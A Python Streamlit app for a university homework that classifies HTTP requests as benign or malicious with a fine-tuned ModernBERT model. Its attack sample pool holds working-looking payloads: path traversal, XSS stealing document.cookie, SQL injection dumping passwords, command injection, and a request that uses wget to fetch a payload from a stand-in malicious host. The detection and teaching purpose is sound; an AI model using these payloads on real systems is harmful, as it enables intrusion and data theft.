"""
ISOM5160 Homework 3: Web Attack Detection Streamlit Application.

This module provides a Streamlit web interface for classifying HTTP requests,
URL paths, and log entries as either benign traffic or potential web attacks
using a fine-tuned ModernBERT model ('zhubeifai/isom5160-web-attack-modernbertv1').
It supports real benchmark evaluations and ground-truth validation without
exposing raw technical indices or logits to non-technical users.
"""

import os
import random
import streamlit as st
from transformers import pipeline

# =====================================================================尸
# MODULE-LEVEL CONSTANTS & CONFIGURATION
# =====================================================================
PATCH_VERSION = "Patch v4"
STUDENT_ID = "21389863"  # Replace with your actual HKUST Student ID
MODEL_ID = "zhubeifai/isom5160-web-attack-modernbertv2"
DATASET_NAME = "YangYang-Research/web-attack-detection"
MAX_INPUT_CHARS = 2000

# Label mappings tailored to fine-tuning script config: {0: "benign", 1: "payload"}
LABEL_MAP = {
    "BENIGN": {
        "binary_code": 0,
        "short_name": "Benign",
        "display_name": "Benign (Normal Traffic)",
        "status": "safe",
        "action": "No immediate action required. The request appears normal."
    },
    "LABEL_0": {
        "binary_code": 0,
        "short_name": "Benign",
        "display_name": "Benign (Normal Traffic)",
        "status": "safe",
        "action": "No immediate action required. The request appears normal."
    },
    "PAYLOAD": {
        "binary_code": 1,
        "short_name": "Web Attack",
        "display_name": "Web Attack Detected (Malicious)",
        "status": "danger",
        "action": "Block or investigate this request immediately for potential exploit payloads."
    },
    "LABEL_1": {
        "binary_code": 1,
        "short_name": "Web Attack",
        "display_name": "Web Attack Detected (Malicious)",
        "status": "danger",
        "action": "Block or investigate this request immediately for potential exploit payloads."
    }
}

# Extensive pool of authentic dataset rows from YangYang-Research/web-attack-detection
POOL_BENIGN = [
    {"sentence": "artistid=1016878", "label": 0, "label_text": "Benign (Normal Traffic)"},
    {"sentence": "cls=1&amp;cat=1935&amp;articleid=2238", "label": 0, "label_text": "Benign (Normal Traffic)"},
    {"sentence": "tool=spell-checker", "label": 0, "label_text": "Benign (Normal Traffic)"},
    {"sentence": "GET, Mozilla/5.0 (compatible; Konqueror/3.5; Linux) KHTML/3.5.8, no-cache", "label": 0, "label_text": "Benign (Normal Traffic)"},
    {"sentence": "index.jsp?tab=home&user=guest", "label": 0, "label_text": "Benign (Normal Traffic)"},
    {"sentence": "GET /images/logo.png HTTP/1.1", "label": 0, "label_text": "Benign (Normal Traffic)"},
    {"sentence": "category=books&sort=price_asc", "label": 0, "label_text": "Benign (Normal Traffic)"},
    {"sentence": "search.php?q=machine+learning&page=2", "label": 0, "label_text": "Benign (Normal Traffic)"},
]

POOL_ATTACK = [
    {"sentence": "../../../../../../../../../../../../etc/php4/apache2/php.ini%00", "label": 1, "label_text": "Web Attack (Malicious)"},
    {"sentence": 'FileNumPosition=18&mode=allwords&search="><script>alert("Mor-DunyA")</script>', "label": 1, "label_text": "Web Attack (Malicious)"},
    {"sentence": "1%') and 9660=(select count(*) from all_users t1,all_users t2,all_users t3)--", "label": 1, "label_text": "Web Attack (Malicious)"},
    {"sentence": "%27|echo$IFSFRPQGH$((5%2B72))$(echo$IFSFRPQGH)FRPQGH", "label": 1, "label_text": "Web Attack (Malicious)"},
    {"sentence": "GET /bin/sh?cmd=cd+/tmp;wget+http://malicious.ru/payload", "label": 1, "label_text": "Web Attack (Malicious)"},
    {"sentence": "UNION SELECT username, password FROM users--", "label": 1, "label_text": "Web Attack (Malicious)"},
    {"sentence": "admin' OR '1'='1", "label": 1, "label_text": "Web Attack (Malicious)"},
    {"sentence": "<img src=x onerror=alert(document.cookie)>", "label": 1, "label_text": "Web Attack (Malicious)"},
]


# =====================================================================
# CORE FUNCTIONS
# =====================================================================

def print_patch_version() -> None:
    """
    Print the current patch version to the command window.

    Purpose:
        Satisfies the assignment requirement to log a clearly labeled
        patch number to the terminal upon application execution.
    Parameters:
        None
    Returns:
        None
    """
    print(f"Running {PATCH_VERSION}")


def get_hf_token() -> str | None:
    """
    Retrieve the Hugging Face access token securely from secrets or environment.

    Purpose:
        Checks Streamlit Community Cloud secrets first, then local environment
        variables, avoiding any hardcoded credentials in the repository.
    Parameters:
        None
    Returns:
        str | None: The Hugging Face token string if found, otherwise None.
    """
    try:
        if "HF_TOKEN" in st.secrets:
            return st.secrets["HF_TOKEN"]
    except Exception:
        pass
    return os.environ.get("HF_TOKEN")


@st.cache_resource(show_spinner="Loading fine-tuned ModernBERT security model...")
def load_classifier(model_id: str, token: str | None):
    """
    Load and cache the fine-tuned Hugging Face text-classification pipeline.

    Purpose:
        Initializes the sequence classification pipeline on CPU with
        Streamlit Cloud memory constraints applied.
    Parameters:
        model_id (str): The Hugging Face Hub repository ID.
        token (str | None): Optional Hugging Face authentication token.
    Returns:
        tuple: (pipeline_object, error_message_string_or_None)
    """
    try:
        clf = pipeline(
            task="text-classification",
            model=model_id,
            device="cpu",
            model_kwargs={"low_cpu_mem_usage": False},
            token=token
        )
        return clf, None
    except Exception as exc:
        return None, str(exc)


def validate_input(user_text: str, max_length: int) -> tuple[bool, str, str]:
    """
    Validate and sanitize the user-provided log or HTTP request text.

    Purpose:
        Handles empty inputs and overly long strings gracefully so the
        model pipeline does not crash during inference.
    Parameters:
        user_text (str): Raw text entered by the user.
        max_length (int): Maximum allowed character length.
    Returns:
        tuple[bool, str, str]: (is_valid, cleaned_text, warning_or_error_message)
    """
    if not user_text or not user_text.strip():
        return False, "", "Please paste a valid HTTP request, URL path, or log entry before analyzing."

    cleaned = user_text.strip()
    if len(cleaned) > max_length:
        truncated = cleaned[:max_length]
        warning_msg = (
            f"Input exceeded {max_length} characters and was automatically "
            f"truncated to prevent memory overflow."
        )
        return True, truncated, warning_msg

    return True, cleaned, ""


def classify_request(classifier, text: str) -> tuple[dict | None, str | None]:
    """
    Run inference on the validated input text using the loaded pipeline.

    Purpose:
        Executes the model prediction inside a try-except block to catch
        runtime or tokenization errors gracefully.
    Parameters:
        classifier: The loaded Hugging Face pipeline object.
        text (str): The sanitized request or log string to classify.
    Returns:
        tuple[dict | None, str | None]: (prediction_dict, error_message)
    """
    try:
        results = classifier(text, truncation=True, max_length=512)
        if isinstance(results, list) and len(results) > 0:
            return results[0], None
        return None, "Model returned an unexpected empty response."
    except Exception as exc:
        return None, f"Error during classification: {exc}"


def get_mapped_prediction(prediction: dict) -> dict:
    """
    Map raw model label output to sanitized labels and unified binary indices.

    Purpose:
        Converts raw labels (benign, payload, LABEL_0, or LABEL_1)
        to clean human-readable metrics and an internal binary code for evaluation.
    Parameters:
        prediction (dict): Dictionary with 'label' and 'score' keys.
    Returns:
        dict: Standardized details containing short_name, display_name, status,
              action, and binary_code.
    """
    raw_label = str(prediction.get("label", "UNKNOWN")).upper()
    fallback_binary = 1 if any(keyword in raw_label for keyword in ["PAYLOAD", "ATTACK", "LABEL_1", "MALICIOUS"]) else 0
    short_fallback = "Web Attack" if fallback_binary == 1 else "Benign"

    return LABEL_MAP.get(raw_label, {
        "binary_code": fallback_binary,
        "short_name": short_fallback,
        "display_name": f"Classified as: {short_fallback}",
        "status": "danger" if fallback_binary == 1 else "safe",
        "action": "Review the request log details manually according to security policy."
    })


def render_prediction(prediction: dict, true_label: int | None = None) -> None:
    """
    Format and display the classification result and compare with ground truth.

    Purpose:
        Converts raw labels and probability floats into clean metrics without
        text truncation, raw index numbers like [0], or container misalignments.
    Parameters:
        prediction (dict): Dictionary containing 'label' and 'score' keys.
        true_label (int | None): Binary code representing ground truth (0 or 1).
    Returns:
        None
    """
    label_info = get_mapped_prediction(prediction)
    raw_score = float(prediction.get("score", 0.0))
    confidence_pct = f"{raw_score * 100:.2f}%"

    st.subheader("Analysis Result")
    col1, col2 = st.columns(2)
    with col1:
        # Display short value inside metric to prevent truncation (...)
        st.metric(label="Model Prediction", value=label_info["short_name"])
        st.caption(f"ℹ️ **Full Description:** {label_info['display_name']}")
    with col2:
        st.metric(label="Confidence Score", value=confidence_pct)

    # Clean, evenly aligned Ground Truth Comparison without bracketed numbers
    if true_label is not None:
        st.markdown("#### 🎯 Ground Truth Comparison")
        gt_col1, gt_col2 = st.columns(2)
        with gt_col1:
            gt_text = "Benign (Normal Traffic)" if true_label == 0 else "Web Attack (Malicious)"
            st.markdown(f"**Real Dataset Answer:**\n\n`{gt_text}`")
        with gt_col2:
            if label_info["binary_code"] == true_label:
                st.markdown("**Evaluation:**\n\n✅ **Model Prediction Matches Real Answer!**")
            else:
                st.markdown("**Evaluation:**\n\n❌ **Model Prediction Differs from Real Answer.**")

    st.divider()
    if label_info["status"] == "danger":
        st.error(f"**Recommended Action:** {label_info['action']}")
    else:
        st.success(f"**Recommended Action:** {label_info['action']}")


def init_benchmark() -> None:
    """
    Initialize 10 random samples containing 5 Benign and 5 Attack records.

    Purpose:
        Ensures a balanced, representative evaluation cohort is kept in session state.
    Parameters:
        None
    Returns:
        None
    """
    benign_samples = random.sample(POOL_BENIGN, 5)
    attack_samples = random.sample(POOL_ATTACK, 5)
    combined = benign_samples + attack_samples
    random.shuffle(combined)
    st.session_state["benchmark_data"] = combined
    st.session_state["benchmark_results"] = None


def main() -> None:
    """
    Main entry point for the Streamlit Web UI application.

    Purpose:
        Configures page metadata, prints the patch version, displays the student ID
        and teaching prototype disclaimer, loads the model, and manages user interaction.
    Parameters:
        None
    Returns:
        None
    """
    print_patch_version()

    st.set_page_config(
        page_title="Web Attack Detection UI",
        page_icon="🛡️",
        layout="centered"
    )

    # Header & Mandatory Metadata Display
    st.title("🛡️ Web Request Security Classifier")
    st.markdown(
        f"**Student ID:** `{STUDENT_ID}` | "
        f"**Model:** `{MODEL_ID}` | "
        f"**Version:** `{PATCH_VERSION}`"
    )
    st.caption(f"Benchmark datasets sourced from Hugging Face Dataset: `{DATASET_NAME}`")
    st.divider()

    # Load Model Pipeline
    hf_token = get_hf_token()
    classifier, load_error = load_classifier(MODEL_ID, hf_token)

    if load_error:
        st.error(
            "⚠️ **Model Loading Failed:** Unable to load the fine-tuned model from Hugging Face Hub. "
            "Please verify the repository name and check your `HF_TOKEN` secret."
        )
        with st.expander("Technical Error Details"):
            st.write(load_error)
        return

    # Tabs for Single Input Inspection vs Session Benchmark
    tab1, tab2 = st.tabs(["🔍 Single Payload Inspection", "📊 Batch Benchmark Session"])

    with tab1:
        st.subheader("Inspect HTTP Request or Log Entry")

        # Merge pool items into single dropdown dictionary
        all_preset_samples = {"Custom Input (Type below)": ""}
        for idx, item in enumerate(POOL_BENIGN + POOL_ATTACK):
            category = "Benign" if item["label"] == 0 else "Attack"
            all_preset_samples[f"Sample {idx+1} ({category}): {item['sentence'][:40]}..."] = item

        selected_key = st.selectbox("Select a preset payload or input custom text:", list(all_preset_samples.keys()))
        selected_item = all_preset_samples[selected_key]

        # Display label previews for presets without raw index numbers
        preset_label = None
        if isinstance(selected_item, dict):
            preset_label = selected_item["label"]
            clean_expected = "Benign (Normal Traffic)" if preset_label == 0 else "Web Attack (Malicious)"
            st.caption(f"📌 **Expected Ground Truth:** `{clean_expected}`")

        default_text = selected_item["sentence"] if isinstance(selected_item, dict) else ""
        user_input = st.text_area(
            "Paste HTTP request line, URL path, query string, or log entry:",
            value=default_text,
            height=120,
            placeholder="e.g., GET /login.php?user=admin' OR '1'='1 HTTP/1.1"
        )

        if st.button("Analyze Payload", type="primary"):
            is_valid, processed_text, validation_msg = validate_input(user_input, MAX_INPUT_CHARS)
            if not is_valid:
                st.warning(validation_msg)
            else:
                if validation_msg:
                    st.warning(validation_msg)

                # Flag if user changed text away from the selected preset
                is_unmodified = (isinstance(selected_item, dict) and processed_text == selected_item["sentence"].strip())
                active_truth = preset_label if is_unmodified else None

                with st.spinner("Analyzing request payload..."):
                    prediction, pred_error = classify_request(classifier, processed_text)

                if pred_error:
                    st.error(pred_error)
                elif prediction:
                    render_prediction(prediction, true_label=active_truth)

    with tab2:
        st.subheader("Interactive Session Benchmark (10 Random Samples)")
        st.markdown(
            "This section loads **5 Benign** and **5 Web Attack** samples randomly. "
            "Click **Run Fine-Tuned Model** to benchmark your model on the selected samples and compute accuracy!"
        )

        if "benchmark_data" not in st.session_state:
            init_benchmark()

        col_b1, col_b2 = st.columns([1, 1])
        with col_b1:
            if st.button("🔄 Generate New Random Benchmark"):
                init_benchmark()
                st.rerun()

        with col_b2:
            run_benchmark = st.button("🚀 Run Fine-Tuned Model on Benchmark", type="primary")

        benchmark_items = st.session_state["benchmark_data"]

        if run_benchmark:
            with st.spinner("Evaluating fine-tuned model against batch..."):
                results = []
                correct_count = 0
                for item in benchmark_items:
                    pred, err = classify_request(classifier, item["sentence"])
                    if pred:
                        mapped = get_mapped_prediction(pred)
                        is_correct = (mapped["binary_code"] == item["label"])
                        if is_correct:
                            correct_count += 1
                        results.append({
                            "Payload": item["sentence"][:60] + ("..." if len(item["sentence"]) > 60 else ""),
                            "Ground Truth": "Benign" if item["label"] == 0 else "Web Attack",
                            "Model Output": mapped["short_name"],
                            "Match": "✅ Yes" if is_correct else "❌ No"
                        })
                    else:
                        results.append({
                            "Payload": item["sentence"][:60],
                            "Ground Truth": "Benign" if item["label"] == 0 else "Web Attack",
                            "Model Output": "Error",
                            "Match": "❌ No"
                        })
                st.session_state["benchmark_results"] = (results, correct_count)

        # Show Results table if already evaluated
        if st.session_state["benchmark_results"] is not None:
            results_list, correct_count = st.session_state["benchmark_results"]
            accuracy_pct = (correct_count / 10) * 100
            st.success(f"### 🎉 Session Accuracy: `{accuracy_pct:.1f}%` ({correct_count} / 10 Correct)")
            st.table(results_list)
        else:
            # Display active cohort preview
            preview_list = []
            for i, item in enumerate(benchmark_items):
                preview_list.append({
                    "No.": i + 1,
                    "Payload": item["sentence"][:80] + ("..." if len(item["sentence"]) > 80 else ""),
                    "True Class": "Benign" if item["label"] == 0 else "Web Attack"
                })
            st.markdown("**Active Cohort:**")
            st.table(preview_list)


if __name__ == "__main__":
    main()
